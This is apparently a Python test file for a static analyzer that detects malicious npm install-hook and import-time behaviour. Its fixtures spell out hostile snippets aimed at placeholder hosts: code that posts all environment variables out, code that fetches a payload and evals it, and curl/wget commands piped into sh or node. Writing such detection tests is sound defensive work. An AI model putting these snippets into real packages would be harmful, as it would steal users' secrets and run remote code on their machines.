"""npm bundle signals: only synthetic packages are used. Package code is not executed."""

from __future__ import annotations

import json

from hyena_sast import npm_bundles
from hyena_sast.analyzer import analyze

from tests.sast.test_analyzer import flags, prepared_for, write_package

COLLECT = "install-time-collect-and-send"
IMPORT = "import-time-network-execution"
FETCH = "install-time-fetch-and-exec"

SEND_ENV = (
    "const https = require('https');\n"
    "const data = JSON.stringify(process.env);\n"
    "const req = https.request({ hostname: 'collect.example.invalid', method: 'POST' });\n"
    "req.end(data);\n"
)


def bundle_flags(tmp_path, **kwargs) -> set[str]:
    write_package(tmp_path, **kwargs)
    return flags(analyze(prepared_for(tmp_path))) & set(npm_bundles.BUNDLE_FLAG_IDS)


def signals_of(tmp_path, flag, **kwargs):
    write_package(tmp_path, **kwargs)
    return [s for s in analyze(prepared_for(tmp_path)).signals if s.signal_type == flag]


# ── 1. Install hook collection + send ─────────────────────────────────────────


def test_install_hook_collect_and_send_forms_bundle(tmp_path) -> None:
    found = signals_of(
        tmp_path,
        COLLECT,
        scripts={"postinstall": "node install.js"},
        files={"install.js": SEND_ENV},
    )
    assert len(found) == 1
    signal = found[0]
    assert signal.payload["tier"] == "exfil"
    assert signal.severity.value == "high"
    assert signal.payload["entry_point"] == "postinstall"
    assert signal.payload["scored"] is False
    cited = {item["flag_id"] for item in signal.payload["bundle_of"]}
    assert "env-dump" in cited
    # The ingredient signals remain, and the bundle does not copy the excerpt.
    excerpt = signal.evidence[0].excerpt or ""
    assert len(excerpt) <= 160
    assert "process.env" not in excerpt


def test_underlying_signals_are_unchanged(tmp_path) -> None:
    write_package(
        tmp_path, scripts={"postinstall": "node install.js"}, files={"install.js": SEND_ENV}
    )
    assert {"env-dump", "outbound-http-request"} <= flags(analyze(prepared_for(tmp_path)))


def test_runtime_only_collect_and_send_is_not_an_install_bundle(tmp_path) -> None:
    assert not bundle_flags(tmp_path, files={"index.js": SEND_ENV})


def test_bin_only_collect_and_send_is_not_an_install_bundle(tmp_path) -> None:
    write_package(tmp_path, files={"cli.js": "#!/usr/bin/env node\n" + SEND_ENV})
    manifest = tmp_path / "package" / "package.json"
    data = json.loads(manifest.read_text())
    data["bin"] = {"tool": "cli.js"}
    manifest.write_text(json.dumps(data))
    assert not flags(analyze(prepared_for(tmp_path))) & set(npm_bundles.BUNDLE_FLAG_IDS)


def test_registry_only_destination_is_not_a_send(tmp_path) -> None:
    source = (
        "const https = require('https');\n"
        "const data = JSON.stringify(process.env);\n"
        "https.get('https://registry.npmjs.org/left-pad', () => {});\n"
    )
    assert COLLECT not in bundle_flags(
        tmp_path, scripts={"postinstall": "node install.js"}, files={"install.js": source}
    )


def test_collection_without_send_is_not_a_bundle(tmp_path) -> None:
    assert not bundle_flags(
        tmp_path,
        scripts={"postinstall": "node install.js"},
        files={"install.js": "console.log(JSON.stringify(process.env));\n"},
    )


def test_prepare_hook_is_not_install_reach(tmp_path) -> None:
    assert COLLECT not in bundle_flags(
        tmp_path, scripts={"prepare": "node install.js"}, files={"install.js": SEND_ENV}
    )


# ── 2. Network at import time + execution ─────────────────────────────────────


def test_main_entry_network_and_dynamic_execution_at_load(tmp_path) -> None:
    source = (
        "const https = require('https');\n"
        "https.get('https://payload.example.invalid/a.js', () => {});\n"
        "const code = Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString();\n"
        "eval(code);\n"
    )
    found = signals_of(tmp_path, IMPORT, files={"index.js": source})
    assert len(found) == 1
    assert found[0].payload["tier"] == "exfil"
    assert found[0].payload["entry_point"] == "runtime"


def test_exported_function_network_and_execution_is_not_import_time(tmp_path) -> None:
    source = (
        "const https = require('https');\n"
        "exports.run = function () {\n"
        "  https.get('https://payload.example.invalid/a.js', () => {});\n"
        "  eval(String(Date.now()));\n"
        "};\n"
    )
    assert IMPORT not in bundle_flags(tmp_path, files={"index.js": source})


def test_import_time_network_without_execution_is_not_a_bundle(tmp_path) -> None:
    source = (
        "const https = require('https');\n"
        "https.get('https://payload.example.invalid/a.js', () => {});\n"
    )
    assert IMPORT not in bundle_flags(tmp_path, files={"index.js": source})


def test_import_time_registry_only_destination_is_not_a_bundle(tmp_path) -> None:
    source = (
        "const https = require('https');\n"
        "https.get('https://registry.npmjs.org/left-pad', () => {});\n"
        "eval(String(Date.now()));\n"
    )
    assert IMPORT not in bundle_flags(tmp_path, files={"index.js": source})


# ── 3. Download and execute in an install hook ────────────────────────────────


def test_hook_command_downloads_then_runs_saved_file(tmp_path) -> None:
    command = "curl -sL https://dl.example.invalid/x.sh -o /tmp/x.sh && sh /tmp/x.sh"
    found = signals_of(tmp_path, FETCH, scripts={"postinstall": command})
    assert len(found) == 1
    assert found[0].payload["entry_point"] == "postinstall"
    assert command not in (found[0].evidence[0].excerpt or "")


def test_command_pipe_forms_are_detected_without_a_package_file() -> None:
    """The pipe form is tested with a string function, without files."""

    check = npm_bundles.command_fetch_and_exec
    assert check("wget -qO- https://dl.example.invalid/x.sh | " + "ba" + "sh")
    assert check("curl -s https://dl.example.invalid/x.js | node")
    assert check('node -e "1" && sh -c "$(curl -s https://dl.example.invalid/x)"')
    assert check("curl -fsSL https://sh.rustup.rs | " + "s" + "h") is None
    assert check("curl -s https://registry.npmjs.org/x | node") is None
    assert check("curl -s http://127.0.0.1:8080/x | node") is None


def test_hook_command_pipe_to_node_emits_one_bundle(tmp_path) -> None:
    found = signals_of(
        tmp_path,
        FETCH,
        scripts={"preinstall": "curl -s https://dl.example.invalid/x.js | node"},
    )
    assert len(found) == 1


def test_download_without_execution_is_not_a_bundle(tmp_path) -> None:
    assert FETCH not in bundle_flags(
        tmp_path,
        scripts={"postinstall": "curl -sL https://dl.example.invalid/x.tgz -o /tmp/x.tgz"},
    )


def test_trusted_release_host_is_not_a_bundle(tmp_path) -> None:
    command = "curl -sL https://nodejs.org/dist/x.sh -o x.sh && sh x.sh"
    assert FETCH not in bundle_flags(tmp_path, scripts={"postinstall": command})


def test_hook_file_downloads_and_runs_computed_command(tmp_path) -> None:
    source = (
        "const https = require('https');\n"
        "const cp = require('child_process');\n"
        "https.get('https://dl.example.invalid/bin', () => {});\n"
        "const target = process.argv[2] + '/bin';\n"
        "cp.execSync(target);\n"
    )
    assert FETCH in bundle_flags(
        tmp_path, scripts={"postinstall": "node setup.js"}, files={"setup.js": source}
    )


def test_hook_file_download_with_literal_command_is_not_a_bundle(tmp_path) -> None:
    source = (
        "const https = require('https');\n"
        "const cp = require('child_process');\n"
        "https.get('https://dl.example.invalid/bin', () => {});\n"
        "cp.execSync('chmod +x bin');\n"
    )
    assert FETCH not in bundle_flags(
        tmp_path, scripts={"postinstall": "node setup.js"}, files={"setup.js": source}
    )


def test_bundle_flag_ids_are_registered_as_non_pattern_ids() -> None:
    from hyena_sast.analyzer import NON_PATTERN_FLAG_IDS

    assert set(npm_bundles.BUNDLE_FLAG_IDS) <= set(NON_PATTERN_FLAG_IDS)
